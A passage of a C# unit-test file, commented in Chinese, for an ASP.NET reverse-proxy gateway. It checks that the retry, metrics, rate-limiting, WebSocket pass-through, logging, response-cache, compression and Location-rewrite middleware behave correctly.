        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";
        context.Response.StatusCode = 200;

        var liveBytes = 0;
        var middleware = new RetryMiddleware(async c =>
        {
            c.Response.ContentType = "application/json";
            for (var i = 0; i < 3; i++)
            {
                await c.Response.Body.WriteAsync(new byte[8]);
                await c.Response.Body.FlushAsync();
                if (sink.Length > liveBytes) liveBytes = (int)sink.Length;
            }
        }, new RetryOptions { Enabled = true, MaxRetries = 1 });

        await middleware.Invoke(context);

        Check(liveBytes > 0, "200 响应必须边写边到达客户端，不能被整段缓冲（SSE/大文件流式能力）");
        Equal(24L, sink.Length, "三块 8 字节应全部写出");
    }

    private static async Task TestRetryReplaysRetryableStatus()
    {
        // 可重试状态码（默认 502/504）在响应未发送前仍要能换节点重放——这是重试唯一有价值的场景。
        var sink = new MemoryStream();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";

        var attempts = 0;
        var middleware = new RetryMiddleware(async c =>
        {
            attempts++;
            if (attempts == 1)
            {
                c.Response.StatusCode = StatusCodes.Status502BadGateway;
                c.Response.ContentType = "text/plain";
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("bad gateway"));
                return;
            }

            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/plain";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("ok"));
        }, new RetryOptions { Enabled = true, MaxRetries = 1, RetryableStatusCodes = new[] { 502, 504 } });

        await middleware.Invoke(context);

        Equal(2, attempts, "502 应触发一次重试");
        Equal(200, context.Response.StatusCode, "重试后应是新节点的 200");
        Equal("ok", Encoding.UTF8.GetString(sink.ToArray()), "客户端只应看到重试后的响应体，不能混入首次失败的 502 正文");
    }

    /// <summary>
    /// 状态码计数已从 ConcurrentDictionary 换成定长数组（100–699，越界归 other）：
    /// 热路径从"取桶锁 + 委托调用"降为一次 Interlocked.Increment。本用例钉死映射关系与越界兜底，
    /// 避免优化把某个状态码算漏（指标一旦漏计，排障时会误判）。
    /// </summary>
    private static Task TestMetricsStatusCodeBuckets()
    {
        var (metrics, _, _) = NewMetrics();

        metrics.RecordEnd(200, "/a", 1);
        metrics.RecordEnd(200, "/a", 1);
        metrics.RecordEnd(404, "/a", 1);
        metrics.RecordEnd(100, "/a", 1);
        metrics.RecordEnd(699, "/a", 1);
        metrics.RecordEnd(0, "/a", 1);     // 越界（低于 100）→ other
        metrics.RecordEnd(700, "/a", 1);   // 越界（高于 699）→ other

        var snapshot = metrics.GetSnapshot();
        Equal(2L, snapshot.StatusCodes[200], "200 应计 2 次");
        Equal(1L, snapshot.StatusCodes[404], "404 应计 1 次");
        Equal(1L, snapshot.StatusCodes[100], "边界 100 必须落桶");
        Equal(1L, snapshot.StatusCodes[699], "边界 699 必须落桶");
        Equal(2L, snapshot.StatusCodes[0], "越界状态码统一归入 other");
        Check(!snapshot.StatusCodes.ContainsKey(700), "越界状态码不应单独成键");
        Equal(7L, snapshot.TotalRequests, "总量与分桶无关，应完整计 7");

        var text = metrics.RenderPrometheus();
        Check(text.Contains("gateway_requests_by_status{code=\"200\"} 2", StringComparison.Ordinal),
            "Prometheus 应输出 200 的计数");
        Check(text.Contains("gateway_requests_by_status{code=\"other\"} 2", StringComparison.Ordinal),
            "Prometheus 应把越界状态码输出为 other 标签");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 路径标签是scan/随机 token 最容易撑爆的高基数维度。上限必须生效：
    /// 新前缀归入 other（总量不丢），且 /metrics 不会被几十 MB 的路径明细拖死。
    /// </summary>
    private static Task TestMetricsPathLabelCap()
    {
        var (metrics, _, _) = NewMetrics(metricsOptions: new MetricsOptions
        {
            IncludePathLabels = true,
            MaxPathLabels = 3
        });

        for (var i = 0; i < 100; i++)
        {
            metrics.RecordEnd(200, $"/r{i}/api/echo", 1);
        }

        Equal(4, metrics.PathLabelCount, "3 个真实前缀 + 1 个 other 桶，不应随请求数增长");
        Equal(97L, metrics.PathLabelOverflow, "超出上限的 97 个前缀应计入溢出计数");
        Equal(100L, metrics.GetSnapshot().TotalRequests, "归入 other 不是丢弃，总量仍须完整");

        var text = metrics.RenderPrometheus();
        Check(text.Contains("gateway_requests_by_path{path=\"other\"} 97", StringComparison.Ordinal),
            "Prometheus 应输出 other 桶的累计计数");
        Check(text.Contains("gateway_metrics_path_labels_overflow_total 97", StringComparison.Ordinal),
            "Prometheus 应输出溢出计数器");

        // 已知前缀仍按原路径细分，不能被 other 吞掉；再打一次后重新渲染应为 2
        metrics.RecordEnd(200, "/r0/api/echo", 1);
        Check(metrics.RenderPrometheus().Contains("gateway_requests_by_path{path=\"/r0\"} 2", StringComparison.Ordinal),
            "表内前缀应继续按原路径计数，不算溢出");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 限流分桶键改成 IPAddress：热路径不再 RemoteIpAddress.ToString()（每请求一个字符串 + 字符串哈希）。
    /// 风险是"不同实例不相等"导致每个请求新建一个桶、限流失效，本用例用全新实例打同一 IP 钉死这点。
    /// </summary>
    private static Task TestRateLimitIpAddressBuckets()
    {
        var state = new RateLimitState(new RateLimitOptions
        {
            PerMinute = 1,
            Burst = 0,
            DelayEnabled = false,
            PerIp = true,
            MaxIpBuckets = 10,
            BucketIdleMinutes = 30
        });

        // 每次都是新的 IPAddress 实例（Kestrel 每请求也这样），必须命中同一个桶
        var first = state.Acquire(System.Net.IPAddress.Parse("10.1.2.3"));
        var second = state.Acquire(System.Net.IPAddress.Parse("10.1.2.3"));
        Check(first.Allowed, "同 IP 首次请求应放行");
        Check(!second.Allowed, "同 IP 第二次请求应被限流（说明命中同一桶，而非每请求新建）");

        var otherIp = state.Acquire(System.Net.IPAddress.Parse("10.1.2.4"));
        Check(otherIp.Allowed, "不同 IP 必须各自独立分桶");

        // 字符串重载保留（管理端/测试/外部调用）：解析同一 IP 也要落到同一个桶
        Check(!state.Acquire("10.1.2.3").Allowed, "字符串重载应解析到同一桶");
        Equal("1", state.LimitHeader, "X-Rate-Limit-Limit 用预格式化常量值");

        // 长稳观测点：分桶数必须能从 /metrics 读出来，否则 soak 里看不到"只涨不降"
        var metrics = new GatewayMetrics(new MetricsOptions(), null, null, state);
        Equal(2, state.BucketCount, "两个不同 IP 应产生两个桶");
        Check(metrics.RenderPrometheus().Contains("gateway_ratelimit_buckets 2", StringComparison.Ordinal),
            "应输出 gateway_ratelimit_buckets 仪表");
        return Task.CompletedTask;
    }

    /// <summary>
    /// WebSocket 升级请求（GET + Connection: Upgrade + Upgrade: websocket）在 101 之后响应体
    /// 变成双向字节流，任何中间件用 MemoryStream/GZipStream 接管它都会让隧道立刻失效。
    /// 单测里没有 IHttpWebSocketFeature，正好覆盖各中间件"按 Upgrade 头兜底"的分支。
    /// </summary>
    private static async Task TestUpgradeRequestsAreNotIntercepted()
    {
        static DefaultHttpContext NewUpgradeContext()
        {
            var context = NewContext("/api/ws");
            context.Request.Headers["Connection"] = "Upgrade";
            context.Request.Headers["Upgrade"] = "websocket";
            return context;
        }

        var payload = new Byte[8192];

        // 1) 压缩：阈值设成 1 字节，普通请求必然被接管；升级请求必须原样直通。
        var compressedContext = NewUpgradeContext();
        compressedContext.Response.ContentType = JsonContentType;
        var compressStream = compressedContext.Response.Body;
        var compression = new ThresholdResponseCompressionMiddleware(
            c => c.Response.Body.WriteAsync(payload.AsMemory()).AsTask(),
            new CompressionOptions { MinimumBodyBytes = 1 });
        await compression.Invoke(compressedContext);
        Check(ReferenceEquals(compressStream, compressedContext.Response.Body), "升级请求不应替换响应体（压缩会破坏双向流）");
        Check(!compressedContext.Response.Headers.ContainsKey("Content-Encoding"), "升级请求不应被压缩");
        Equal(payload.Length, (Int32)((MemoryStream)compressStream).Length, "升级响应的字节应原样落到目标流");

        // 2) 重试：GET 本来是可重试方法，但升级请求不可重放（帧序列有状态），必须零缓冲直通。
        var retrySink = new MemoryStream();
        var retryContext = new DefaultHttpContext();
        retryContext.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(retrySink));
        retryContext.Request.Method = "GET";
        retryContext.Request.Headers["Connection"] = "Upgrade";
        retryContext.Request.Headers["Upgrade"] = "websocket";
        retryContext.Response.StatusCode = StatusCodes.Status101SwitchingProtocols;
        var retry = new RetryMiddleware(async c =>
        {
            await c.Response.Body.WriteAsync(payload.AsMemory());
            await c.Response.Body.FlushAsync();
        }, new RetryOptions { Enabled = true, MaxRetries = 3 });
        await retry.Invoke(retryContext);
        Equal(payload.Length, (Int32)retrySink.Length, "升级响应的字节应立刻到达目标流（不被重试缓冲）");

        // 3) 日志：即便显式开启响应体记录，也不能接管升级请求的响应体。
        try
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;

            var logContext = NewUpgradeContext();
            logContext.Response.ContentType = JsonContentType;
            var logStream = logContext.Response.Body;
            var logging = new ProxyLoggingMiddleware(
                c => c.Response.Body.WriteAsync(payload.AsMemory()).AsTask(),
                new ProxyLoggingOptions { Enabled = true, LogRequestBody = true, LogResponseBody = true });
            await logging.Invoke(logContext);
            Check(ReferenceEquals(logStream, logContext.Response.Body), "日志不应为升级请求接管响应体");
            Equal(payload.Length, (Int32)((MemoryStream)logStream).Length, "升级响应的字节应原样透传");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }
    }

    private static Task TestProxyLoggingDefaults()    {
        var options = new ProxyLoggingOptions();
        Check(!options.LogRequestBody, "请求体日志必须默认关闭（每请求一次全量拷贝 + 敏感数据落盘）");
        Check(!options.LogResponseBody, "响应体日志必须默认关闭（会 MemoryStream 接管 Response.Body）");
        Check(!options.LogRequestHeaders, "请求头日志必须默认关闭");
        Equal(true, options.Enabled, "代理日志本身仍应默认开启（只记元数据）");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 回归：网关自有日志必须真的进入 Microsoft.Extensions.Logging 管道。
    /// 历史问题：XTrace 自成一体、不读 Logging 配置，于是"配置写 Warning、日志照旧按 Info 全量输出"，
    /// 压测里表现为每请求白拼一整行再扔掉（约 20% 吞吐）。本用例钉死三件事：
    /// 级别双向映射、category 固定为 Gateway、异常按对象传递（否则堆栈丢失）。
    /// </summary>
    private static Task TestLoggingAdapter()
    {
        // 1) 级别双向映射：任何一边漏一个级别，日志就会在某一档"凭空消失"
        Equal(MsLogLevel.Warning, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.Warn), "Warn 应映射为 Warning");
        Equal(MsLogLevel.Trace, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.All), "All 应映射为 Trace");
        Equal(MsLogLevel.None, XTraceLoggerAdapter.ToMicrosoft(NewLife.Log.LogLevel.Off), "Off 应映射为 None");
        Equal(NewLife.Log.LogLevel.Info, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.Information), "Information 应映射为 Info");
        Equal(NewLife.Log.LogLevel.Fatal, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.Critical), "Critical 应映射为 Fatal");
        Equal(NewLife.Log.LogLevel.Off, XTraceLoggerAdapter.FromMicrosoft(MsLogLevel.None), "None 应映射为 Off");

        var sink = new CapturingLoggerFactory();
        var adapter = new XTraceLoggerAdapter(sink);
        try
        {
            NewLife.Log.XTrace.Log = adapter;

            // 版本横幅每进程只写一次，先触发掉再清空，否则它会混进下面的断言
            NewLife.Log.XTrace.WriteLine(String.Empty);
            sink.Entries.Clear();

            Equal(XTraceLoggerAdapter.DefaultCategory, adapter.Category, "网关日志必须落在 Gateway 这个 category 下");
            Equal("Gateway", sink.LastCategory, "CreateLogger 应使用默认 category");

            // 2) Info：正常透传，消息原样（不走 String.Format，JSON 花括号不受影响）
            adapter.Level = NewLife.Log.LogLevel.Info;
            NewLife.Log.XTrace.WriteLine("{\"path\":\"/api/echo\",\"code\":0}");
            Equal(1, sink.Entries.Count, "Info 应写一条");
            Equal(MsLogLevel.Information, sink.Entries[0].Level, "Info 应映射为 Information");
            Equal("{\"path\":\"/api/echo\",\"code\":0}", sink.Entries[0].Message, "含花括号的消息不应被当占位符");

            // 3) 闸门在 NewLife 侧：Warn 及以上才放行，Info 连拼串都不该发生
            adapter.Level = NewLife.Log.LogLevel.Warn;
            NewLife.Log.XTrace.WriteLine("dropped");
            Equal(1, sink.Entries.Count, "Warn 级别下 Info 不应写出");

            NewLife.Log.XTrace.WriteException(new InvalidOperationException("boom"));
            Equal(2, sink.Entries.Count, "异常应按 Error 写出");
            Equal(MsLogLevel.Error, sink.Entries[1].Level, "WriteException 应落在 Error");
            Check(sink.Entries[1].Exception is InvalidOperationException, "异常必须按对象传递，否则堆栈丢失");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }

        return Task.CompletedTask;
    }

    /// <summary>级别被过滤时，ProxyLogging 必须零成本透传：不建计时器、不接管响应流。</summary>
    private static async Task TestProxyLoggingLevelShortCircuit()
    {
        var adapter = new XTraceLoggerAdapter(new CapturingLoggerFactory());
        try
        {
            NewLife.Log.XTrace.Log = adapter;

            var probe = typeof(ProxyLoggingMiddleware)
                .GetMethod("IsInfoEnabled", System.Reflection.BindingFlags.NonPublic | System.Reflection.BindingFlags.Static)!;

            adapter.Level = NewLife.Log.LogLevel.Warn;
            Equal(false, (bool)probe.Invoke(null, null)!, "Warn 级别下不应认为 Info 会输出");

            var nextCalled = 0;
            var middleware = new ProxyLoggingMiddleware(_ => { nextCalled++; return Task.CompletedTask; },
                new ProxyLoggingOptions { Enabled = true });
            var context = new DefaultHttpContext();
            var body = context.Response.Body;
            await middleware.Invoke(context);
            Equal(1, nextCalled, "短路也必须调用下游");
            Equal(body, context.Response.Body, "短路不应接管响应流");

            adapter.Level = NewLife.Log.LogLevel.Info;
            Equal(true, (bool)probe.Invoke(null, null)!, "Information 级别下应认为 Info 会输出");
        }
        finally
        {
            NewLife.Log.XTrace.Log = NewLife.Log.Logger.Null;
        }
    }

    /// <summary>
    /// 文件 provider：日志统一进 ILoggerFactory 之后，默认 provider 只有 Console/Debug，
    /// 服务与 IIS 场景会一条日志都留不下。这个用例确认转发链路（级别映射 + category 前缀）没断。
    /// </summary>
    private static Task TestFileLoggerProvider()
    {
        var sink = new CapturingNewLifeLog();
        var provider = new NewLifeFileLoggerProvider(sink, owns: false);
        var logger = provider.CreateLogger("Yarp");

        logger.Log(MsLogLevel.Information, default, "hello", null, static (s, _) => s);
        logger.Log(MsLogLevel.Critical, default, "fatal", null, static (s, _) => s);

        Equal(2, sink.Entries.Count, "两条日志都应落盘");
        Equal(NewLife.Log.LogLevel.Info, sink.Entries[0].Level, "Information 应映射为 Info");
        Equal("[Yarp] hello", sink.Entries[0].Message, "应带 category 前缀，便于区分网关与框架日志");
        Equal(NewLife.Log.LogLevel.Fatal, sink.Entries[1].Level, "Critical 应映射为 Fatal");

        // 异常必须原文进文件（否则排障时只剩一句 message）
        var ex = new InvalidOperationException("boom");
        logger.Log(MsLogLevel.Error, default, "failed", ex, static (s, _) => s);
        Check(sink.Entries[2].Message.Contains("boom") && sink.Entries[2].Message.Contains("InvalidOperationException"), "异常类型与消息都必须落盘");

        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 本轮修复回归（缓存/压缩/重试/Location）

    private static async Task TestCacheStreamsThrough()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var (metrics, _, _) = NewMetrics();
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var liveAfterFlush = -1;
        var sink = new MemoryStream();

        var middleware = new ResponseCacheMiddleware(async c =>
        {
            calls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "application/json";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("first"));
            await c.Response.Body.FlushAsync();
            liveAfterFlush = (int)sink.Length;
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("second"));
        }, options, cache, metrics);

        var first = new DefaultHttpContext();
        first.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        first.Request.Method = "GET";
        first.Request.Path = "/stream";
        first.Request.Host = new HostString("gw.test");

        await middleware.Invoke(first);

        Equal(5, liveAfterFlush, "首块 Flush 后必须立刻到达客户端（不能等后端写完才整段吐出）");
        Equal("firstsecond", Encoding.UTF8.GetString(sink.ToArray()), "流式响应内容应完整");
        Equal(1L, metrics.GetGovernanceSnapshot().CacheStores, "未超上限的流式响应仍应写入缓存");

        var second = new DefaultHttpContext();
        second.Request.Method = "GET";
        second.Request.Path = "/stream";
        second.Request.Host = new HostString("gw.test");
        second.Response.Body = new MemoryStream();
        await middleware.Invoke(second);

        Equal(1, calls, "第二次应命中缓存（流式响应同样可缓存）");
        Equal("firstsecond", Encoding.UTF8.GetString(((MemoryStream)second.Response.Body).ToArray()), "缓存体应完整");
    }

    private static async Task TestCacheSkipsEventStream()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var middleware = new ResponseCacheMiddleware(async c =>
        {
            calls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/event-stream";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("data: x\n\n"));
            await c.Response.Body.FlushAsync();
        }, options, cache);

        for (var i = 0; i < 2; i++)
        {
            var ctx = NewContext("/sse");
            ctx.Request.Host = new HostString("gw.test");
            await middleware.Invoke(ctx);
        }

        Equal(2, calls, "text/event-stream 不应被缓存（长连接流不适用于响应缓存）");
        Equal(0, cache.Count, "事件流不应占用缓存条目");
    }

    private static async Task TestCacheKeyIsolation()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var (metrics, _, _) = NewMetrics();
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var middleware = new ResponseCacheMiddleware(async c =>
        {
            calls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/plain";
            if (c.Request.Path == "/enc")
            {
                c.Response.Headers.Vary = "Accept-Encoding";
                if (c.Request.Headers.AcceptEncoding.ToString() == "gzip")
                {
                    c.Response.Headers.ContentEncoding = "gzip";
                    await c.Response.Body.WriteAsync(new byte[] { 0x1f, 0x8b, 0x08, 0x00 });
                }
                else
                {
                    await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("plain"));
                }
                return;
            }
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("host:" + c.Request.Host.Value));
        }, options, cache, metrics);

        static DefaultHttpContext Req(string path, string host, string? acceptEncoding = null)
        {
            var ctx = new DefaultHttpContext();
            ctx.Request.Method = "GET";
            ctx.Request.Path = path;
            ctx.Request.Host = new HostString(host);
            if (acceptEncoding is not null) ctx.Request.Headers.AcceptEncoding = acceptEncoding;
            ctx.Response.Body = new MemoryStream();
            return ctx;
        }

        var a1 = Req("/same", "a.example.com");
        await middleware.Invoke(a1);
        var b1 = Req("/same", "b.example.com");
        await middleware.Invoke(b1);
        var a2 = Req("/same", "a.example.com");
        await middleware.Invoke(a2);

        Equal("host:a.example.com", Encoding.UTF8.GetString(((MemoryStream)a2.Response.Body).ToArray()),
            "不同 Host 不得串缓存，A 站点应命中自己的项");
        Equal("host:b.example.com", Encoding.UTF8.GetString(((MemoryStream)b1.Response.Body).ToArray()),
            "B 站点应得到自己的内容");
        Equal(2, calls, "同 Host 命中、跨 Host 未命中");

        var g1 = Req("/enc", "a.example.com", "gzip");
        await middleware.Invoke(g1);
        var g2 = Req("/enc", "a.example.com", "gzip");
        await middleware.Invoke(g2);

        Equal(3, calls, "gzip 变体第二次应命中缓存");
        Equal("gzip", g2.Response.Headers.ContentEncoding.ToString(),
            "缓存命中必须恢复 Content-Encoding，否则客户端会拿到乱码");
        Equal("text/plain", g2.Response.ContentType, "缓存命中应恢复 Content-Type");
        Check(g2.Response.Headers.Vary.ToString().Contains("Accept-Encoding", StringComparison.Ordinal),
            "缓存命中应恢复 Vary");
        Equal(4L, ((MemoryStream)g2.Response.Body).Length, "缓存体应为原始 gzip 字节");

        var p1 = Req("/enc", "a.example.com", "identity");
        await middleware.Invoke(p1);

        Equal(4, calls, "不同 Accept-Encoding 不得命中同一缓存条目");
        Check(!p1.Response.Headers.ContainsKey("Content-Encoding"), "未压缩变体不应带 Content-Encoding");
        Equal("plain", Encoding.UTF8.GetString(((MemoryStream)p1.Response.Body).ToArray()), "未压缩变体内容");
    }

    private static async Task TestCacheSkipsUnsupportedVary()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var middleware = new ResponseCacheMiddleware(async c =>
        {
            calls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/plain";
            c.Response.Headers.Vary = "Origin";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("vary"));
        }, options, cache);

        for (var i = 0; i < 2; i++)
        {
            var ctx = NewContext("/vary?k=1");
            ctx.Request.Host = new HostString("gw.test");
            await middleware.Invoke(ctx);
        }

        Equal(2, calls, "Vary: Origin 的响应无法仅用当前 key 区分，必须不缓存");
    }

    private static async Task TestCacheResponsePolicies()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var (metrics, _, _) = NewMetrics();
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var middleware = new ResponseCacheMiddleware(async c =>
        {
            calls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/plain";
            switch (c.Request.Path.Value)
            {
                case "/no-store":
                    c.Response.Headers.CacheControl = "no-store";
                    break;
                case "/private":
                    c.Response.Headers.CacheControl = "private, max-age=60";
                    break;
                case "/no-cache":
                    c.Response.Headers.CacheControl = "no-cache";
                    break;
                case "/zero":
                    c.Response.Headers.CacheControl = "public, max-age=0";
                    break;
                case "/cookie":
                    c.Response.Headers.CacheControl = "public, max-age=60";
                    c.Response.Headers.SetCookie = "sid=abc; Path=/";
                    break;
                case "/big-known":
                    c.Response.Headers.CacheControl = "public, max-age=60";
                    c.Response.ContentLength = 8L * 1024 * 1024 + 1;
                    break;
                default:
                    c.Response.Headers.CacheControl = "public, max-age=60";
                    break;
            }
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("ok:" + c.Request.Path));
        }, options, cache, metrics);

        foreach (var path in new[] { "/no-store", "/private", "/no-cache", "/zero", "/cookie", "/big-known" })
        {
            for (var i = 0; i < 2; i++)
            {
                var ctx = NewContext(path);
                ctx.Request.QueryString = new QueryString("?k=1");
                ctx.Request.Host = new HostString("gw.test");
                await middleware.Invoke(ctx);
                Equal("ok:" + path, Encoding.UTF8.GetString(((MemoryStream)ctx.Response.Body).ToArray()),
                    $"{path} 即使不缓存也必须完整透传给客户端");
            }
        }
        Equal(12, calls, "禁止缓存的响应每次请求都必须回源");
        Equal(0, cache.Count, "禁止缓存的响应不得写入缓存");

        // Range 请求直接绕过缓存（即使响应是 200）。
        for (var i = 0; i < 2; i++)
        {
            var ctx = NewContext("/range");
            ctx.Request.QueryString = new QueryString("?k=1");
            ctx.Request.Host = new HostString("gw.test");
            ctx.Request.Headers.Range = "bytes=0-1";
            await middleware.Invoke(ctx);
        }
        Equal(14, calls, "Range 请求不得命中缓存");
        Equal(2L, metrics.GetGovernanceSnapshot().CacheBypassed, "Range 请求应计绕过");

        // 长度未知但实际超过 8MB：必须停止捕获并释放缓冲，后续仍完整透传。
        var bigCalls = 0;
        var bigMiddleware = new ResponseCacheMiddleware(async c =>
        {
            bigCalls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "application/octet-stream";
            c.Response.Headers.CacheControl = "public, max-age=60";
            var chunk = new byte[1024 * 1024];
            for (var i = 0; i < 9; i++) await c.Response.Body.WriteAsync(chunk);
        }, options, cache);
        var big1 = NewContext("/unknown-big");
        big1.Request.Host = new HostString("gw.test");
        await bigMiddleware.Invoke(big1);
        var big2 = NewContext("/unknown-big");
        big2.Request.Host = new HostString("gw.test");
        await bigMiddleware.Invoke(big2);
        Equal(2, bigCalls, "超过 8MB 的响应不应被缓存");
        Equal(9L * 1024 * 1024, ((MemoryStream)big1.Response.Body).Length, "超限后剩余字节仍必须完整透传");
        Equal(0, cache.Count, "超限响应不得占用缓存条目");

        // 正常公开可缓存响应仍应命中。
        var ok1 = NewContext("/ok");
        ok1.Request.QueryString = new QueryString("?k=1");
        ok1.Request.Host = new HostString("gw.test");
        await middleware.Invoke(ok1);
        var ok2 = NewContext("/ok");
        ok2.Request.QueryString = new QueryString("?k=1");
        ok2.Request.Host = new HostString("gw.test");
        await middleware.Invoke(ok2);
        Equal(15, calls, "正常公开响应应命中缓存");
        Equal(1, cache.Count, "正常公开响应应写入一条缓存");
        Equal("ok:/ok", Encoding.UTF8.GetString(((MemoryStream)ok2.Response.Body).ToArray()), "缓存内容");
        Equal("public, max-age=60", ok2.Response.Headers.CacheControl.ToString(), "缓存命中应恢复 Cache-Control");
    }

    private static async Task TestCompressionChunkedStartSkipsSmall()
    {
        var payload = Encoding.UTF8.GetBytes("small-chunked-body");

        // 先 StartAsync（头即将发出）再写小块：旧实现会在 StartAsync 里 force 成压缩。
        var (startedSmall, startedBody) = await RunCompressionAsync(new CompressionOptions(), async c =>
        {
            c.Response.ContentType = JsonContentType;
            await c.Features.Get<IHttpResponseBodyFeature>()!.StartAsync();
            await c.Response.Body.WriteAsync(payload.AsMemory());
        });
        Check(!startedSmall.Response.Headers.ContainsKey("Content-Encoding"),
            "StartAsync 时不足阈值的小响应不得被压缩");
        Check(startedBody.SequenceEqual(payload), "StartAsync 小响应应原样透传");

        // 先写不足阈值的一块，再 StartAsync，再写剩余部分：字节顺序必须保持且不压缩。
        var (buffered, bufferedBody) = await RunCompressionAsync(new CompressionOptions(), async c =>
        {
            c.Response.ContentType = JsonContentType;
            await c.Response.Body.WriteAsync(payload.AsMemory(0, 6));
            await c.Features.Get<IHttpResponseBodyFeature>()!.StartAsync();
            await c.Response.Body.WriteAsync(payload.AsMemory(6));
        });
        Check(!buffered.Response.Headers.ContainsKey("Content-Encoding"),
            "缓冲不足阈值后 StartAsync 应锁定透传");
        Check(bufferedBody.SequenceEqual(payload), "已缓冲前缀与后续字节必须按顺序完整写出");
    }

    private static async Task TestRetryDropsPartialPrefixOnError()
    {
        var (metrics, _, _) = NewMetrics();
        var sink = new MemoryStream();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";

        var attempts = 0;
        var middleware = new RetryMiddleware(async c =>
        {
            attempts++;
            // 502 会进入前缀缓冲（可重试），随后上游写出半截错误页才断连。
            c.Response.StatusCode = StatusCodes.Status502BadGateway;
            c.Response.ContentType = "text/plain";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("partial-502"));
            throw new IOException("upstream reset");
        }, new RetryOptions { Enabled = true, MaxRetries = 1, RetryOnConnectionError = true }, metrics);

        var threw = false;
        try
        {
            await middleware.Invoke(context);
        }
        catch (IOException)
        {
            threw = true;
        }

        Check(threw, "上游连接异常应向上抛出，由外层 500 兜底");
        Equal(2, attempts, "连接异常应重试一次");
        Equal(0L, sink.Length, "上游写出半截后断连时不得把截断内容发给客户端");
        Equal(1L, metrics.GetGovernanceSnapshot().RetryExhausted, "重试预算耗尽计数");
        Equal(1L, metrics.GetGovernanceSnapshot().RetryFailures, "重试失败计数");
    }

    private static async Task TestLocationRewriteOnStarting()
    {
        var options = new LocationRewriteOptions { Enabled = true, UseRequestHostAsPublic = true };

        var feature = new TestResponseFeature();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseFeature>(feature);
        context.Request.Method = "GET";
        context.Request.Scheme = "https";
        context.Request.Host = new HostString("gw.example.com");

        var middleware = new LocationRewriteMiddleware(async c =>
        {
            c.Response.StatusCode = StatusCodes.Status302Found;
            c.Response.Headers.Location = "http://127.0.0.1:5101/login?next=1#top";
            await feature.TriggerOnStartingAsync(); // 模拟服务器在发送响应头前触发 OnStarting
            feature.HasStarted = true;               // await _next 返回时响应已开始（旧实现会在这里跳过）
        }, options);

        await middleware.Invoke(context);

        Equal("https://gw.example.com/login?next=1#top", feature.Headers.Location.ToString(),
            "内网后端 Location 必须在头发出前改写为公网入口（响应已 Start 也要生效）");

        // 外部 OAuth 跳转不得被改成网关主机
        var oauthFeature = new TestResponseFeature();
        var oauthContext = new DefaultHttpContext();
        oauthContext.Features.Set<IHttpResponseFeature>(oauthFeature);
        oauthContext.Request.Method = "GET";
        oauthContext.Request.Scheme = "https";
        oauthContext.Request.Host = new HostString("gw.example.com");
        var oauthMw = new LocationRewriteMiddleware(async c =>
        {
            c.Response.StatusCode = StatusCodes.Status302Found;
            c.Response.Headers.Location = "https://accounts.example.org/oauth/authorize?client_id=abc";
            await oauthFeature.TriggerOnStartingAsync();
            oauthFeature.HasStarted = true;
        }, options);
        await oauthMw.Invoke(oauthContext);
        Equal("https://accounts.example.org/oauth/authorize?client_id=abc", oauthFeature.Headers.Location.ToString(),
            "外部域名跳转应保持原样，不能被改写为网关主机");

